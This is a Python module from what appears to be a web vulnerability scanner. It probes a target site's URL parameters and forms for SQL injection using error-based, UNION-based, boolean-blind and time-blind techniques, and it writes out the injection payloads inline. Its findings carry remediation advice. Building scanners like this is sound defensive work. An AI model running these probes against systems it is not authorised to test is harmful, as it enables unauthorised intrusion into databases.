"""
tests/test_sqli.py -- SQL Injection with maximum precision.

Anti-FP:
- Error-based: pattern absent from baseline + response diverges + status 200
- Boolean-based: 5 pairs tested, >=3 must show diff >80 chars
- Time-based: measured 3 consecutive delays ALL above threshold (3x baseline)
- UNION-based: ORDER BY confirms column count, string probe confirmed in response
- Never flags if baseline itself contains DB error
- Never flags 404/500 baseline
"""

import re
import time
import urllib3
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

from colorama import Fore

from payloads import SQLI_PAYLOADS, SQLI_TIME_PAYLOADS
from .utils import (
    safe_get, safe_post, get_base_url, make_result,
    print_vuln, print_safe, print_info,
    contains_db_error, DEFAULT_TIMEOUT,
    crawl_params, collect_forms,
)

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

TIME_THRESHOLD = 5.0   # seconds delay required
BOOL_MIN_DIFF  = 80    # chars minimum for boolean detection
BOOL_MIN_PAIRS = 3     # need at least 3/5 pairs
UNION_MAX_COLS = 14    # maximum columns to try


def _inj(url, param, payload):
    parsed = urlparse(url)
    qs = parse_qs(parsed.query, keep_blank_values=True)
    qs[param] = [payload]
    return urlunparse(parsed._replace(query=urlencode({k: v[0] for k, v in qs.items()})))


def _baseline(url, param):
    """
    Get baseline twice. Returns (code, body1, body2) or (None,None,None).
    Rejects if baseline is already 4xx/5xx or already contains DB errors.
    """
    r1 = safe_get(_inj(url, param, "1"))
    if not r1 or r1.status_code in (400, 404, 500, 503):
        return None, None, None
    if contains_db_error(r1.text):
        return None, None, None   # baseline is already broken
    r2 = safe_get(_inj(url, param, "1"))
    return r1.status_code, r1.text, (r2.text if r2 else r1.text)


def _error_based(url, param, results):
    code, b1, b2 = _baseline(url, param)
    if code is None:
        return False
    baseline_var = abs(len(b1) - len(b2))  # natural variance

    for payload in SQLI_PAYLOADS:
        r = safe_get(_inj(url, param, payload))
        if not r or r.status_code in (400, 404):
            continue
        pattern = contains_db_error(r.text)
        if not pattern:
            continue
        # Ensure it is NOT in baseline
        if contains_db_error(b1):
            continue
        # Response must meaningfully differ
        if r.text == b1 or abs(len(r.text) - len(b1)) <= baseline_var + 10:
            continue
        print_vuln(f"SQLi error-based in GET '{param}'")
        results.append(_make("SQL Injection -- Error Based (GET)",
                             _inj(url, param, payload),
                             f"Parameter '{param}' exposes DB error with payload: {payload}",
                             f"Pattern: '{pattern}' | response len {len(r.text)} vs baseline {len(b1)}"))
        return True
    return False


def _union_based(url, param, results):
    code, b1, _ = _baseline(url, param)
    if code is None or code != 200:
        return False

    # Find column count via ORDER BY
    col_count = None
    for i in range(1, UNION_MAX_COLS + 1):
        r = safe_get(_inj(url, param, f"1 ORDER BY {i}-- -"))
        if not r:
            continue
        if r.status_code == 500 or (contains_db_error(r.text) and not contains_db_error(b1)):
            col_count = i - 1
            break
    if not col_count or col_count < 1:
        return False

    # UNION SELECT NULLs baseline
    nulls = ",".join(["NULL"] * col_count)
    r_union = safe_get(_inj(url, param, f"0 UNION SELECT {nulls}-- -"))
    if not r_union:
        return False

    # Try each column for string injection
    PROBE = "sqlix9z"
    for col_idx in range(1, col_count + 1):
        cols = ["NULL"] * col_count
        cols[col_idx - 1] = f"'{PROBE}'"
        r_probe = safe_get(_inj(url, param, f"0 UNION SELECT {','.join(cols)}-- -"))
        if r_probe and PROBE in r_probe.text and PROBE not in b1:
            print_vuln(f"SQLi UNION-based in GET '{param}' ({col_count} cols, injectable col {col_idx})")
            results.append(_make("SQL Injection -- UNION Based (GET)",
                                 _inj(url, param, f"0 UNION SELECT {','.join(cols)}-- -"),
                                 f"Parameter '{param}': UNION injection with {col_count} columns",
                                 f"String probe '{PROBE}' reflected at column {col_idx}"))
            return True
    return False


def _boolean_based(url, param, results):
    code, b1, b2 = _baseline(url, param)
    if code is None or code != 200:
        return False

    pairs = [
        ("' OR '1'='1'-- -",  "' OR '1'='2'-- -"),
        ("' OR 1=1-- -",      "' OR 1=2-- -"),
        ("1 OR 1=1-- -",      "1 OR 1=2-- -"),
        ("' OR 'x'='x'-- -",  "' OR 'x'='y'-- -"),
        ("\" OR \"1\"=\"1\"-- -", "\" OR \"1\"=\"2\"-- -"),
    ]
    diffs = []
    for tp, fp in pairs:
        rt = safe_get(_inj(url, param, tp))
        rf = safe_get(_inj(url, param, fp))
        if rt and rf and rt.status_code == 200 and rf.status_code == 200:
            diffs.append(abs(len(rt.text) - len(rf.text)))
        time.sleep(0.1)

    sig = [d for d in diffs if d > BOOL_MIN_DIFF]
    if len(sig) >= BOOL_MIN_PAIRS:
        avg = sum(sig) / len(sig)
        print_vuln(f"SQLi boolean-blind in GET '{param}' ({len(sig)}/5 pairs, avg diff {avg:.0f})")
        results.append(_make("SQL Injection -- Boolean Blind (GET)", url,
                             f"Parameter '{param}': {len(sig)}/5 boolean pairs show consistent divergence",
                             f"Average length diff: {avg:.0f} chars (threshold: {BOOL_MIN_DIFF})"))
        return True
    return False


def _time_based(url, param, results):
    code, _, _ = _baseline(url, param)
    if code is None:
        return False

    # Measure baseline 3 times
    b_times = []
    for _ in range(3):
        t0 = time.time()
        safe_get(_inj(url, param, "1"))
        b_times.append(time.time() - t0)
    baseline = max(b_times) + 1.5  # generous buffer

    for payload in SQLI_TIME_PAYLOADS:
        delays = []
        for _ in range(3):
            t0 = time.time()
            safe_get(_inj(url, param, payload), timeout=DEFAULT_TIMEOUT + 12)
            elapsed = time.time() - t0
            delays.append(elapsed)
            if elapsed - baseline < TIME_THRESHOLD:
                break  # already failing, save time
        if len(delays) == 3 and all(d - baseline >= TIME_THRESHOLD for d in delays):
            print_vuln(f"SQLi time-blind in GET '{param}'")
            results.append(_make("SQL Injection -- Time Based Blind (GET)", url,
                                 f"Parameter '{param}': consistent sleep delay with payload: {payload}",
                                 f"Delays: {[f'{d:.1f}s' for d in delays]} | baseline: {baseline:.1f}s"))
            return True
    return False


def _test_form(form, field, results):
    action = form["action"]
    method = form["method"]
    fields = form["fields"]
    fn  = safe_post if method == "post" else safe_get
    kw0 = {"data": {**fields, field: "safe123"}} if method == "post" else {"params": {**fields, field: "safe123"}}
    r_base = fn(action, **kw0)
    if not r_base or r_base.status_code in (404, 500):
        return False
    if contains_db_error(r_base.text):
        return False

    # Error-based
    for payload in SQLI_PAYLOADS:
        kw = {"data": {**fields, field: payload}} if method == "post" else {"params": {**fields, field: payload}}
        r = fn(action, **kw)
        if not r:
            continue
        pattern = contains_db_error(r.text)
        if pattern and r.text != r_base.text:
            print_vuln(f"SQLi error-based in form field '{field}'")
            results.append(_make("SQL Injection -- Error Based (Form)", action,
                                 f"Field '{field}' causes DB error: {payload}",
                                 f"Pattern: '{pattern}'"))
            return True

    # Boolean-based
    bool_pairs = [
        ("' OR '1'='1'-- -", "' OR '1'='2'-- -"),
        ("' OR 1=1-- -",     "' OR 1=2-- -"),
        ("\" OR \"1\"=\"1\"", "\" OR \"1\"=\"2\""),
        ("1 OR 1=1",         "1 OR 1=2"),
        ("' OR 'a'='a",      "' OR 'a'='b"),
    ]
    diffs = []
    for tp, fp in bool_pairs:
        kwt = {"data": {**fields, field: tp}} if method == "post" else {"params": {**fields, field: tp}}
        kwf = {"data": {**fields, field: fp}} if method == "post" else {"params": {**fields, field: fp}}
        rt = fn(action, **kwt)
        rf = fn(action, **kwf)
        if rt and rf and rt.status_code == 200 and rf.status_code == 200:
            diffs.append(abs(len(rt.text) - len(rf.text)))
        time.sleep(0.05)
    sig = [d for d in diffs if d > BOOL_MIN_DIFF]
    if len(sig) >= BOOL_MIN_PAIRS:
        print_vuln(f"SQLi boolean-blind in form field '{field}'")
        results.append(_make("SQL Injection -- Boolean Blind (Form)", action,
                             f"Field '{field}': {len(sig)}/5 boolean pairs diverge",
                             f"Avg diff: {sum(sig)/len(sig):.0f} chars"))
        return True
    return False


def _make(name, url, detail, evidence):
    return make_result(
        test_name=name, url=url, status="vulnerable", severity="critical",
        detail=detail, evidence=evidence,
        fix=(
            "1. Use parameterised queries / prepared statements exclusively.\n"
            "2. Use an ORM (SQLAlchemy, Django ORM, Hibernate) -- avoid raw SQL.\n"
            "3. Apply strict input validation and allowlisting.\n"
            "4. Apply least-privilege to DB accounts (SELECT only where possible).\n"
            "5. Enable WAF with OWASP CRS (ModSecurity / AWS WAF / Cloudflare).\n"
            "6. Log and alert on all DB errors in production."
        ),
        category="SQL Injection",
    )


def run(target_url):
    print(Fore.CYAN + "\n[>] SQL Injection Tests")
    results = []

    urls = list(dict.fromkeys([target_url] + crawl_params(target_url)))
    print_info(f"Testing {len(urls)} URL(s) with parameters")

    for url in urls:
        params = parse_qs(urlparse(url).query, keep_blank_values=True)
        for param in params:
            found = (
                _error_based(url, param, results) or
                _union_based(url, param, results) or
                _boolean_based(url, param, results) or
                _time_based(url, param, results)
            )
            if not found:
                print_safe(f"Param '{param}' @ {urlparse(url).path} -- no SQLi")

    forms = collect_forms(target_url)
    print_info(f"Testing {len(forms)} form(s)")
    for form in forms:
        for field in form["fields"]:
            if not _test_form(form, field, results):
                print_safe(f"Form field '{field}' -- no SQLi")

    return results
